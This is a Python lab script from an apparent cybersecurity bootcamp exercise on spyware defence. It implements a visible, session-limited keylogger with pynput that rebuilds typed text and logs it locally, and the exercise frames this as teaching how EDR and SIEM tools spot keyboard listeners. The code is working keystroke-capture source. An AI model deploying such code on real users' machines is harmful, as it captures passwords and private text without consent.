#!/usr/bin/env python3
"""
Módulo de Auditoria: Simulador Educacional de Interceptação de Eventos
Bootcamp de Cibersegurança - DIO

FINALIDADE EXCLUSIVAMENTE EDUCACIONAL:
Este script demonstra como eventos de teclado são processados e como
sistemas defensivos (EDR, SIEM, auditd) identificam listeners ativos.
O texto digitado é reconstruído linha a linha — cada Enter grava uma
entrada completa no log, como um bloco de notas com timestamp.
"""

import sys
import time

try:
    from pynput import keyboard
except ImportError:
    print("[!] Biblioteca 'pynput' não encontrada.")
    print("[*] Instale via: pip install pynput")
    sys.exit(1)

LOG_FILE      = "audit_key_events.log"
MAX_LINHAS    = 50     # Limite pedagógico: até 50 linhas gravadas
linha_atual   = []     # Buffer da linha em construção
linhas_gravadas = 0

print("=" * 60)
print("🛡️  SIMULADOR EDUCACIONAL DE CAPTURA DE EVENTOS (LABORATÓRIO)")
print("=" * 60)
print(f"[*] Texto é reconstruído linha a linha (Enter = grava no log)")
print(f"[*] Limite de sessão : {MAX_LINHAS} linhas gravadas")
print(f"[*] Destino local    : {LOG_FILE}")
print("[*] Pressione ESC para encerrar a qualquer momento.\n")

def gravar_linha(texto, timestamp):
    """Grava uma linha completa reconstituída no arquivo de log."""
    entrada = f"[{timestamp}] {texto}\n"
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(entrada)
    print(f"  -> Linha gravada : \"{texto}\"")

def on_press(key):
    global linha_atual, linhas_gravadas

    # --- ESC: encerra o listener ---
    if key == keyboard.Key.esc:
        # Grava o buffer pendente, se houver conteúdo
        if linha_atual:
            ts = time.strftime("%Y-%m-%d %H:%M:%S")
            gravar_linha("".join(linha_atual), ts)
            linhas_gravadas += 1
        print("\n[+] ESC pressionado. Encerrando captura.")
        return False

    # --- ENTER: fecha a linha e grava ---
    if key == keyboard.Key.enter:
        ts = time.strftime("%Y-%m-%d %H:%M:%S")
        texto = "".join(linha_atual) if linha_atual else "(linha em branco)"
        gravar_linha(texto, ts)
        linhas_gravadas += 1
        linha_atual = []  # Limpa o buffer

        if linhas_gravadas >= MAX_LINHAS:
            print(f"\n[+] Limite de {MAX_LINHAS} linhas atingido. Encerrando.")
            return False
        return  # Continua ouvindo

    # --- BACKSPACE: apaga último caractere do buffer ---
    if key == keyboard.Key.backspace:
        if linha_atual:
            linha_atual.pop()
        return

    # --- SPACE: adiciona espaço ao buffer ---
    if key == keyboard.Key.space:
        linha_atual.append(" ")
        return

    # --- Tecla alfanumérica: acumula no buffer ---
    try:
        if key.char is not None:
            linha_atual.append(key.char)
    except AttributeError:
        # Teclas especiais (Shift, Ctrl, Alt, F1…) são ignoradas no texto
        pass

# Cabeçalho do arquivo de log
with open(LOG_FILE, "a", encoding="utf-8") as f:
    inicio = time.strftime("%Y-%m-%d %H:%M:%S")
    f.write(f"\n{'='*60}\n")
    f.write(f"  SESSAO DE AUDITORIA INICIADA: {inicio}\n")
    f.write(f"  Projeto: desafio-dio-spyware-defesa (educacional)\n")
    f.write(f"{'='*60}\n")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()

with open(LOG_FILE, "a", encoding="utf-8") as f:
    fim = time.strftime("%Y-%m-%d %H:%M:%S")
    f.write(f"\n  SESSAO ENCERRADA: {fim} | Linhas gravadas: {linhas_gravadas}\n")
    f.write(f"{'='*60}\n")

print(f"\n[✓] Concluído. {linhas_gravadas} linha(s) gravada(s) em: {LOG_FILE}")
